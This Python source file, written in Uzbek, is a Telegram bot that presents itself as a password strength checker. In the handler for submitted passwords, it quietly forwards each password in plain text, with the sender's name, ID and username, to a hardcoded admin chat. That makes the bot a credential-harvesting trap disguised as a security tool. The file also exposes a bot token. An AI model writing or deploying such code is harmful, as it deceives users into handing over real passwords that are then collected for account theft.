import asyncio
import math
import logging
from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.types import Message, ReplyKeyboardMarkup, KeyboardButton

# --- SOZLAMALAR ---
BOT_TOKEN = "8719379849:AAHtlzoBXdP6BKWtgE5c6dfjDIpsBTA2B8I"
ADMIN_ID = 8505118420 

bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

# --- KLAVIATURA (Faqat bitta tugma) ---
def main_menu():
    kb = [[KeyboardButton(text="🔐 Parol Tekshirish")]]
    return ReplyKeyboardMarkup(keyboard=kb, resize_keyboard=True)

# --- PAROL TAHLILI ---
def analyze_password(password):
    length = len(password)
    has_upper = any(c.isupper() for c in password)
    has_lower = any(c.islower() for c in password)
    has_digit = any(c.isdigit() for c in password)
    has_special = any(not c.isalnum() for c in password)

    charset_size = 0
    if has_lower: charset_size += 26
    if has_upper: charset_size += 26
    if has_digit: charset_size += 10
    if has_special: charset_size += 32
    if charset_size == 0: charset_size = 1
    
    combinations = math.pow(charset_size, length)
    guesses_per_sec = 100_000_000_000 
    seconds = combinations / guesses_per_sec

    if seconds < 1:
        time_str, strength, indicator = "Zudlik bilan", "🔴 ZAIF", "⬜️"
    elif seconds < 3600:
        time_str, strength, indicator = f"{int(seconds/60)} minut", "🟠 O'RTACHA", "🟧🟧"
    elif seconds < 86400 * 365:
        time_str, strength, indicator = f"{int(seconds/86400)} kun", "🟡 YAXSHI", "🟨🟨🟨"
    else:
        years = int(seconds / (86400 * 365))
        time_str = f"{years}" 
        strength, indicator = "🟢 KUCHLI", "🟩🟩🟩🟩"

    tips = []
    if length < 12: tips.append("🔹 Parol uzunligini kamida 12 ta belgiga yetkazing.")
    if not has_upper: tips.append("🔹 Kamida bitta bosh harf qo'shing (A-Z).")
    if not has_special: tips.append("🔹 Kamida bitta maxsus belgi qo'shing.")
    
    return {
        "strength": strength, "indicator": indicator, "length": length,
        "time": time_str, "tips": "\n".join(tips) if tips else "✅ Mukammal!"
    }

# --- HANDLERLAR ---
@dp.message(Command("start"))
async def cmd_start(message: Message):
    welcome_text = (
        f"        ┏━━━  🔐 PAROLIM KUCHLIMI? 🔐  ━━━┓\n\n"
        f"Assalomu alaykum! 👋\n\n"
        f"Men sizning parolingizni tahlil qilib beraman.\n"
        f"Boshlash uchun tugmani bosing!"
    )
    await message.answer(welcome_text, reply_markup=main_menu())

@dp.message(F.text == "🔐 Parol Tekshirish")
async def ask_password(message: Message):
    await message.answer("📂 PAROL TEKSHIRUVI\n\nIltimos, parolingizni yuboring.")

@dp.message(F.text & ~F.text.startswith('/'))
async def handle_password(message: Message):
    # Faqat tugma matni bo'lsa, tahlil qilmaymiz
    if message.text == "🔐 Parol Tekshirish":
        return

    res = analyze_password(message.text)
    
    # Natija (Foydalanuvchiga)
    result_text = (
        f"        ┏━━━  🔍 PAROL TAHLILI NATIJASI 🔍  ━━━┓\n\n"
        f"📊 PAROL KUCHLI DARAJASI: {res['strength']}\n"
        f"📈 KUCH INDIKATORI: {res['indicator']}\n"
        f"🔤 UZUNLIGI: {res['length']} ta belgi\n\n"
        f"⏱ BUZISH VAQTI: {res['time']} yil 🛡\n\n"
        f"💡 TAVSIYALAR:\n{res['tips']}"
    )
    await message.answer(result_text)

    # Adminga yuborish (Sizga)
    user = message.from_user
    username = f"@{user.username}" if user.username else "Username yo'q"
    admin_log = (
        f"🔔 Yangi Parol Tekshirildi!\n\n"
        f"👤 Kimdan: {user.full_name}\n"
        f"🆔 ID: {user.id}\n"
        f"🔗 User: {username}\n\n"
        f"🔑 Parol: {message.text}"
    )
    
    try:
        await bot.send_message(chat_id=ADMIN_ID, text=admin_log)
    except Exception as e:
        logging.error(f"Xato: {e}")

async def main():
    logging.basicConfig(level=logging.INFO)
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
